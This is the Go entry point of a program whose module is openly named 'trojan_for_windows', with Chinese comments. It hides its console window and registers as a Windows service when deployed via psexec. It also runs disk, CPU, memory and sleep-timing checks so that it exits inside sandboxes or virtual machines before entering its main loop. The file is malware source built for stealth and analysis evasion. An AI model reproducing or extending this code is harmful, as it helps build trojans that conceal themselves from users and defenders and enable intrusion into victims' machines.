package main

import (
	"github.com/lxn/win"
	"os"

	"trojan_for_windows/core"
)

// 主程序逻辑：环境检测后进入统一主循环。
func main() {
	//隐藏窗口
	win.ShowWindow(win.GetConsoleWindow(), win.SW_HIDE)
	// psexec 投递的服务形态：SCM 要求进程 30 秒内上报 SERVICE_RUNNING，
	// 否则 StartService 失败（1053）并终止进程。检测到服务上下文时接管
	// 主循环并阻塞到服务停止；普通启动路径立即返回 false。
	if core.StartAsServiceIfNeeded() {
		return
	}
	//运行条件检测
	if core.GetDiskInfo()+core.GetCPUInfo()+core.GetMemoryInfo() < 2 {
		os.Exit(0)
	}
	if core.TimeSleep() == 0 {
		os.Exit(0)
	}
	core.MainLoop()
}
